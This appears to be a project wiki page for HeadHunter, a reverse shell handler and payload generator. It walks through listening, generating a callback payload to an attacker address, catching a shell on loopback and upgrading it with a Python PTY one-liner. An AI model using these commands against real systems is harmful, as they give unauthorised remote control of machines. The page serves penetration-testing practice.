# Welcome to the HeadHunter Wiki!

HeadHunter is a more direct reverse shell handling alternative to netcat that supports payload generation for Microsoft Windows (64 and 32 bit) and GNU/Linux based operating systems. 

HeadHunter is meant to only run on GNU/Linux based attack hosts. HeadHunter is specifically tested on Kali and ParrotSec attack hosts.

## Dependencies
1. GCC - GNU C Compiler: This really isn't a "dependency" as much as it's need for compilation of HeadHunter (As of right now I don't have a pre compiled binary present on the repo)
2. Make: Used for simplicity sake to install binaries and compile. Again this isn't really a "dependency" as you could compile without make but it makes things easier.
3. Mingw-w64: The MingW GCC tool chain allows GCC cross compilation to Windows for HeadHunter payloads and binaries (This isn't a "dependency" unless you want to cross compile.)

The HeadHunter reverse shell server can compile and run with full functionality even if you don't have any of these dependencies, but they are highly recommended to increase HeadHunter's functionality. 

### Other Notes
The HeadHunter reverse shell handler is a viable alternative to the netcat connection handler (nc -lvnp). In fact, a large portion of the code is inspired by it. HeadHunter works with all the reverse shell payloads that netcat is compatible with. (Powershell, php, ruby, python, bash, etc.)  Unlike netcat, the plan is for HeadHunter to act as a multi handler using the `select()` function. Currently HeadHunter can receive and handle multiple socket connections from different clients (and store their file descriptors into an array), but unfortunately HeadHunter has no way to switch between them. This feature will be particularly daunting to add since I'll likely have to reformat a large portion of code. 

## Getting Started
After getting HeadHunter installed using the instructions in the Readme, you can officially start using it.

After issuing the command 

`
headhunter -h
`

You should see some text displayed like this:

```
Commands
--------------------------------------------------------
-h, --help                                             displays this help menu
-l, --listen <port>                                    starts a listening HeadHunter server on a specified port
-g, --generate <Payload Generation Options>            generates a reverse shell payload to connect back to a recruiter session


Payload Generation Options
--------------------------------------------------------
-p, --port <port>                                      port for the reverse shell to connect back on
-o, --output <outputfile>                              file to output payload to
-w, --platform <platform>                              file payload platform specific (linux, win32, or win64)
-l, --localhost <address>                              address that the payload will connect back to (address of attacker server)
```

This indicates that HeadHunter has been successfully installed.

You can start listening on port 1337 by using:

`
headhunter -l 1337
`

To generate a payload, all of the generation options must be specified

For example:

The command

`
headhunter -g -p 1337 -o payload -w linux -l 127.0.0.1
`

would generate a payload with a connect back port of 1337, with the name payload, using the platform "linux", with a connect back address of our local loopback address. (just for testing purposes)

After issuing the command, HeadHunter should output something similar to:

```
Generating payload...
gcc /usr/lib/headhunter/payload_linux.c -D PORT=1337 -D LHOST='"127.0.0.1"' -o payload
Successfully generated payload for platform linux
```

The second line shows the gcc command issued to the operating system to compile your payload, and the third line confirms that you have successfully compiled the payload for the platform specified.

Now once you have your payload, you can execute it:

`
./payload
`

Then you should see this on your listener:

```
Connection received with 127.0.0.1

starting control session - type "help" for commands
```

The control session is where I hopefully add post exploitation modules for the GNU/Linux payload (as this currently doesn't exist for the Windows payload). Including the ability to send and exfiltrate files, and a whole host of other things.

Entering the `shell` command to the payload will drop us into a raw reverse shell connection.

You should see that a reverse shell process opens and HeadHunter displays the PID:

```Reverse shell session started on PID <number>```

You should now be able to issue operating system commands and get back output, for example:

```
Reverse shell session started on PID 4177
whoami
logan
```

If this isn't good enough then I suggest escalating to a fully functional TTY reverse shell using any of the various methods.

For example if the host has python installed:

```
Reverse shell session started on PID 4177
whoami
logan
python3 -c 'import pty;pty.spawn("/bin/bash")'
[logan@DevMachine /home/logan/Dev]$ 
```

Now the prompt and other terminal features should be fully available, and you have yourself a fully escalated TTY reverse shell connection with your host.

Of course this is just an example and walkthrough on how to get a local reverse shell connection. Until the custom payload is advanced enough I recommend only running reverse shell connections in memory through whatever method works for you. Until I add commands to the command session the included payload doesn't add anything special that a python, ruby, php, netcat, etc, reverse shell payload doesn't have.

Hopefully after reading this you have a greater understanding of the software.

Happy Hacking!
